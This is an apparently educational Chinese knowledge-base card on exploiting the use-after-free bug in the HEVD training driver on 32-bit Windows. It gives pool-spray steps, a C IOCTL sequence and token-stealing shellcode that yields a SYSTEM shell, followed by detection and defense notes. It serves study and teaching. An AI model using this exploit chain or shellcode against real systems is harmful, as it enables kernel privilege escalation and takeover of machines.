---
id: binary-pwn-kernel-hevd-nonpaged-pool-uaf-fake-object-callback
title: HEVD NonPagedPool UAF：同尺寸 FakeObject 覆盖悬空回调指针执行内核 shellcode
type: scenario
domain: binary
path: binary/pwn/kernel
technique: hevd-nonpaged-pool-uaf-fake-object-callback
aliases:
- HEVD UseAfterFree
- 非分页池 UAF
- FakeObject 回调劫持
- g_UseAfterFreeObject 悬空指针
- USE_AFTER_FREE Callback
- Windows 内核 UAF 提权
tags:
- pwn
- kernel
- windows
- hevd
- uaf
- nonpaged-pool
- pool-spray
- shellcode
- token-steal
- ioctl
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V745
  verified_at: '2026-11-14T09:28:20+08:00'
  notes: 已对照原文核对：USE_AFTER_FREE/FAKE_OBJECT 均 0x58、free 后未置空 g_UseAfterFreeObject、FakeObject 前 4 字节覆盖 Callback、ALLOC/FREE/ALLOC_FAKE/USE 四步 IOCTL 序列与原文一致；已修正 token shellcode 注释（Win7 x86：UniqueProcessId=0xB4、ActiveProcessLinks.Flink=0xB8、Token=0xF8，原卡误写 UniqueProcessId=0xB8）；PoC 未在实验环境复跑。
---

## 一句话结论

Windows 驱动 HEVD 的 Use-After-Free 练习中，`FreeUaFObject` 用 `ExFreePoolWithTag` 释放非分页池对象后没有把全局指针 `g_UseAfterFreeObject` 置空；攻击者随后触发 `AllocateFakeObject` 申请同样 0x58 字节的对象复刻同一块内存，并把用户数据的前 4 字节伪造成 `USE_AFTER_FREE.Callback`，再次触发 `UseUaFObject` 时驱动调用该回调指针，控制流直达用户态内核 shellcode，最终窃取 SYSTEM Token 提权。

## 原理

- **漏洞对象与布局**：`USE_AFTER_FREE` 结构是 `{ FunctionPointer Callback; CHAR Buffer[0x54]; }`，共 0x58 字节；Callback 位于偏移 0。`AllocateUaFObject` 用 `ExAllocatePoolWithTag(NonPagedPool, 0x58, POOL_TAG)` 分配并设置 `Callback = &UaFObjectCallback`，把地址存入全局 `g_UseAfterFreeObject`。
- **释放后未置空**：`FreeUaFObject` 在非 SECURE 分支只调用 `ExFreePoolWithTag((PVOID)g_UseAfterFreeObject, POOL_TAG)`，不执行 `g_UseAfterFreeObject = NULL`，全局指针成为悬空指针（原文注释明确这是 vanilla UAF）。
- **同尺寸替换**：`AllocateFakeObject` 同样以 `ExAllocatePoolWithTag(NonPagedPool, 0x58, POOL_TAG)` 分配，结构为 `FAKE_OBJECT { CHAR Buffer[0x58]; }`；它先 `ProbeForRead` 校验用户指针，再 `RtlCopyMemory` 把用户提供的 0x58 字节原样复制进内核对象。由于两个结构大小相同，释放后的原 UAF 块会被这次分配复用。
- **回调劫持**：FAKE_OBJECT 的 Buffer 覆盖同一地址后，用户数据的前 4 字节（x86）正好落在原 `Callback` 字段。`UseUaFObject` 执行 `if (g_UseAfterFreeObject->Callback) g_UseAfterFreeObject->Callback();` 时，就从这块已被伪造的内存读取函数指针并调用——控制流转移到用户提供的地址。
- **为什么能执行用户态 shellcode**：目标为 32 位 Windows（示例 shellcode 用 `fs:[0x124]` 取 KTHREAD，属 Win7 x86 布局），SMEP 未开启时 Ring0 可直接执行用户页；用户态用 `VirtualAlloc(PAGE_EXECUTE_READWRITE)` 分配 payload 并把地址写进 FakeObject 起始 4 字节。
- **池布局为什么需要喷喷**：非分页池分配器不保证下一次同尺寸分配一定复用刚释放的块；先用大量同尺寸（约 0x60）对象占位、再间隔释放制造空洞，可显著提高 FakeObject 恰好落在 UAF 槽位的概率（具体喷喷手法见关联卡）。
- **提权收尾**：回调中的 shellcode 从当前 KTHREAD 取 EPROCESS，沿 ActiveProcessLinks 遍历并比较 UniqueProcessId 为 4 的 System 进程，把其 Token 写入当前进程（Win7 x86 示例偏移：KTHREAD 加 0x50 得 Process，EPROCESS 加 0xB4 为 UniqueProcessId、加 0xB8 为 ActiveProcessLinks.Flink、加 0xF8 为 Token），返回用户态后 `CreateProcessA("cmd.exe")` 得到 SYSTEM shell。

## 触发条件

- 目标加载存在 UAF 的驱动（如 HEVD），且普通用户可打开设备句柄并发送对应 IOCTL（HEVD 默认允许）。
- 驱动释放对象后不置空全局/悬空指针，且存在同尺寸的分配接口可写入攻击者控制的数据（HEVD 的 AllocateFakeObject）。
- 对象起始处存在函数指针/回调并被再次使用（UseUaFObject 调用 Callback）。
- 能进行非分页池布局控制（堆喷/挖洞）以提高同槽复用概率；目标未启用 SMEP 等阻止用户页执行的内核缓解，或已有对应绕过。
- 示例为 32 位 Windows；64 位下需调整结构大小、指针宽度与 EPROCESS 偏移。

## 利用步骤

1. 用 `CreateFile("\\\\.\\HackSysExtremeVulnerableDriver", GENERIC_READ|GENERIC_WRITE, ...)` 获取设备句柄；确认 IOCTL 号（如 `CTL_CODE(FILE_DEVICE_UNKNOWN, 0x804, METHOD_NEITHER, FILE_ANY_ACCESS)`）与功能对应关系。
2. 设计非分页池喷喷：分配大量约 0x58/0x60 字节对象（HEVD 场景可直接用 NtAllocateReserveObject 的 IoCompletionReserve，见关联卡），间隔释放制造空洞。
3. 发送 `HACKSYS_EVD_IOCTL_ALLOCATE_UAF_OBJECT` 分配 UAF 对象（应落入某个空洞）。
4. 发送 `HACKSYS_EVD_IOCTL_FREE_UAF_OBJECT` 释放，全局指针悬空但未置空。
5. 用户态 `VirtualAlloc` 准备 token 窃取 shellcode；构造 0x58 字节 FakeObject，前 4 字节为 payload 地址。
6. 循环发送 `HACKSYS_EVD_IOCTL_ALLOCATE_FAKE_OBJECT`，用 FakeObject 填充剩余空洞，争取覆盖 UAF 槽位。
7. 发送 `HACKSYS_EVD_IOCTL_USE_UAF_OBJECT` 触发 `g_UseAfterFreeObject->Callback()`，执行 shellcode 窃取 System Token。
8. 用户态 `CreateProcessA("C:\\Windows\\System32\\cmd.exe")` 打开 SYSTEM 权限命令行。

## PoC

```c
// 核心调用序列（省略喷喷与错误处理）
HANDLE dev = CreateFile("\\\\.\\HackSysExtremeVulnerableDriver",
                        GENERIC_READ | GENERIC_WRITE, NULL, NULL, OPEN_EXISTING, NULL, NULL);
DWORD bytesRet = 0;
BYTE inBuffer[1024]; memset(inBuffer, 'A', sizeof(inBuffer));

// 1) 分配 UAF 对象  2) 释放（不置空）  3) 用 FakeObject 覆盖回调  4) 再次使用
DeviceIoControl(dev, HACKSYS_EVD_IOCTL_ALLOCATE_UAF_OBJECT, inBuffer, sizeof(inBuffer), NULL, 0, &bytesRet, NULL);
DeviceIoControl(dev, HACKSYS_EVD_IOCTL_FREE_UAF_OBJECT,     inBuffer, sizeof(inBuffer), NULL, 0, &bytesRet, NULL);

LPVOID payloadAddr = VirtualAlloc(NULL, payloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
memcpy(payloadAddr, tokenStealShellcode, payloadSize);
BYTE fake[0x58] = {0};
memcpy(fake, &payloadAddr, 4);           // FakeObject.Buffer[0..3] -> 原 Callback 字段
for (int i = 0; i < holes / 2; i++)
    DeviceIoControl(dev, HACKSYS_EVD_IOCTL_ALLOCATE_FAKE_OBJECT, fake, 0x58, NULL, 0, &bytesRet, NULL);

DeviceIoControl(dev, HACKSYS_EVD_IOCTL_USE_UAF_OBJECT, inBuffer, sizeof(inBuffer), NULL, 0, &bytesRet, NULL);
CreateProcessA("C:\\Windows\\System32\\cmd.exe", NULL, NULL, NULL, 0, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi);
```

```asm
; 原文 Win7 x86 token 窃取 shellcode 关键片段（示意）
pushad
mov eax, fs:[0x124]        ; KTHREAD
mov eax, [eax+0x50]        ; KTHREAD.ApcState.Process -> 当前 EPROCESS
mov ecx, eax               ; 保存当前进程
mov ebx, [eax+0xF8]        ; 当前 EPROCESS.Token
mov edx, 4                 ; System PID
loop:
mov eax, [eax+0xB8]        ; ActiveProcessLinks.Flink -> 下一进程
sub eax, 0xB8              ; 回退到下一 EPROCESS 基址
cmp [eax+0xB4], edx        ; 比较 UniqueProcessId 是否为 4
jne loop
mov edx, [eax+0xF8]        ; System Token
mov [ecx+0xF8], edx        ; 写入当前进程 Token
popad
xor eax, eax
ret
```

说明：PoC 按原文流程与 payload 整理，未在实验环境复跑；偏移仅对应示例的 32 位 Windows 版本，64 位需重查。

## 变体与关联

- 变体：任意「释放不置空 + 同尺寸可写分配 + 对象内回调/虚表/函数指针」的驱动 UAF 都可套用；回调目标可改为内核 ROP 链、任意地址写（data-only）或 `PreviousMode` 清零。
- 变体：无需 user-mode shellcode 时，也可把回调指向内核 gadget 做 ROP；SMEP 开启时需先 CR4 绕过。
- 关联：[[binary-pwn-kernel-nonpaged-pool-spray-ntallocatereserveobject-holes]]（本例依赖的非分页池喷喷/挖洞）、[[binary-pwn-heap-uaf-function-pointer-hijack]]（用户态同型 UAF 回调劫持原理）、[[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]（token 窃取 shellcode 的跨版本写法）、[[binary-pwn-kernel-windows-driver-stack-overflow-ioctl-ret-hijack]]（同系列 HEVD 栈溢出入口）、[[binary-pwn-kernel-windows-smep-bypass-cr4-rop]]（SMEP 开启时的执行前提）。
- 边界：SECURE 编译分支（释放后置 NULL）、对象大小不匹配、FakeObject 内容被驱动校验（如回调地址范围检查）、启用 SMEP/HVCI 且无绕过时链不成立。

## 检测与防御

- 检测：驱动中 `ExFreePoolWithTag` 后未 `NULL` 全局指针；对同一池块先 free 再被不同 IOCTL 写入/调用；非分页池出现大量 0x60 同尺寸分配后间隔释放；内核回调跳转到用户地址（无 SMEP 时可执行，日志/ETW 可见异常内核 RIP）。
- 防御：释放后立即置空指针；对象内回调调用前校验地址位于内核模块范围；启用 SMEP/SMAP/KVA Shadow/HVCI 与内核 CFG；对 IOCTL 输入做严格校验并最小化内核可执行内存；驱动签名与攻击面收敛。
